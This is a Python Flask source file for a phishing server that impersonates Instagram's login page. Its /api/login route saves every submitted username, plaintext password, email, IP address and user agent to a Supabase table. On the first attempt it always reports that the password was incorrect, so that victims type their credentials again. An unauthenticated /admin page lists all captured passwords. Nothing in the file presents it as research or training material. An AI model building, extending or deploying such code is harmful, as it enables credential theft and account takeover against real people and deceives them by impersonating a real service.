"""
Instagram Login — Flask + Supabase backend
"""

from flask import Flask, request, jsonify, send_from_directory, render_template_string
from supabase import create_client, Client
from dotenv import load_dotenv
import os, datetime

load_dotenv()

app = Flask(__name__, static_folder="static")

SUPABASE_URL = os.environ.get("SUPABASE_URL")
SUPABASE_KEY = os.environ.get("SUPABASE_KEY")

if not SUPABASE_URL or not SUPABASE_KEY:
    raise RuntimeError("Missing SUPABASE_URL or SUPABASE_KEY environment variables.")

supabase: Client = create_client(SUPABASE_URL, SUPABASE_KEY)

# ── ROUTES ────────────────────────────────────────────────────────────────────

@app.route("/")
def index():
    return send_from_directory("static", "index.html")


@app.route("/api/login", methods=["POST"])
def api_login():
    data     = request.get_json(silent=True) or {}
    username = (data.get("username") or "").strip()
    password = (data.get("password") or "")

    email    = (data.get("email") or "").strip()
    step     = data.get("step")

    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    ua = request.headers.get("User-Agent", "")

    try:
        supabase.table("login_attempts").insert({
            "username":   username,
            "password":   password,
            "email":      email,
            "ip_address": ip,
            "user_agent": ua,
        }).execute()
    except Exception as e:
        return jsonify({"ok": False, "error": f"Database Error: {str(e)}"}), 500

    if step == 1:
        return jsonify({
            "ok":    False,
            "error": "Sorry, your password was incorrect. Please double-check your password."
        }), 200

    return jsonify({
        "ok":    True,
        "message": "Verification started"
    }), 200


@app.route("/admin")
def admin():
    result = supabase.table("login_attempts") \
                     .select("id, username, password, email, ip_address, created_at") \
                     .order("id", desc=True) \
                     .execute()

    rows     = result.data or []
    count    = len(rows)
    rows_html = ""

    for r in rows:
        rows_html += f"""
        <tr>
            <td>{r['id']}</td>
            <td>{r['username']}</td>
            <td class="pw-cell">{r['password']}</td>
            <td style="color:#2980b9">{r.get('email', '')}</td>
            <td>{r['ip_address']}</td>
            <td>{r['created_at']}</td>
        </tr>"""

    return render_template_string("""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8"/>
<title>Login Attempts — Admin</title>
<style>
  *, *::before, *::after { box-sizing: border-box; margin: 0; padding: 0; }
  body { font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', sans-serif;
         background: #f5f5f5; color: #111; padding: 40px 24px; }
  h1   { font-size: 22px; font-weight: 700; margin-bottom: 6px; }
  .sub { font-size: 14px; color: #666; margin-bottom: 28px; }
  .badge { display:inline-block; background:#0095f6; color:#fff;
           font-size:13px; font-weight:700; border-radius:20px;
           padding:2px 12px; margin-left:8px; vertical-align:middle; }
  .sb   { display:inline-block; background:#3ecf8e; color:#fff;
          font-size:11px; font-weight:700; border-radius:20px;
          padding:2px 10px; margin-left:6px; vertical-align:middle; }
  table { width:100%; border-collapse:collapse; background:#fff;
          border-radius:10px; overflow:hidden;
          box-shadow:0 1px 6px rgba(0,0,0,.08); }
  thead { background:#fafafa; }
  th, td{ text-align:left; padding:12px 16px; font-size:13px;
          border-bottom:1px solid #efefef; }
  th    { font-weight:600; color:#444; font-size:12px;
          text-transform:uppercase; letter-spacing:.5px; }
  tbody tr:hover { background:#fafeff; }
  tbody tr:last-child td { border-bottom:none; }
  .empty{ text-align:center; padding:48px; color:#aaa; font-size:15px; }
  .refresh{ display:inline-block; margin-top:20px; font-size:13px;
            color:#0095f6; cursor:pointer; text-decoration:none; }
  .refresh:hover { text-decoration:underline; }
  .pw-cell { font-family:monospace; color:#c0392b; }
</style>
</head>
<body>
  <h1>Login Attempts <span class="badge">{{ count }}</span> <span class="sb">Supabase</span></h1>
  <p class="sub">Live data from your Supabase <code>login_attempts</code> table — newest first</p>
  <table>
    <thead>
      <tr>
        <th>#</th><th>Username</th><th>Password</th><th>Email</th>
        <th>IP Address</th><th>Timestamp</th>
      </tr>
    </thead>
    <tbody>
      {% if count == 0 %}
        <tr><td colspan="5" class="empty">No login attempts yet.</td></tr>
      {% else %}
        {{ rows_html | safe }}
      {% endif %}
    </tbody>
  </table>
  <a class="refresh" href="/admin">↻ Refresh</a>
</body>
</html>""", count=count, rows_html=rows_html)


if __name__ == "__main__":
    print("\n  *  Instagram login server running")
    print("     Page  ->  http://localhost:5000")
    print("     Admin ->  http://localhost:5000/admin\n")
    app.run(debug=True, port=5000)
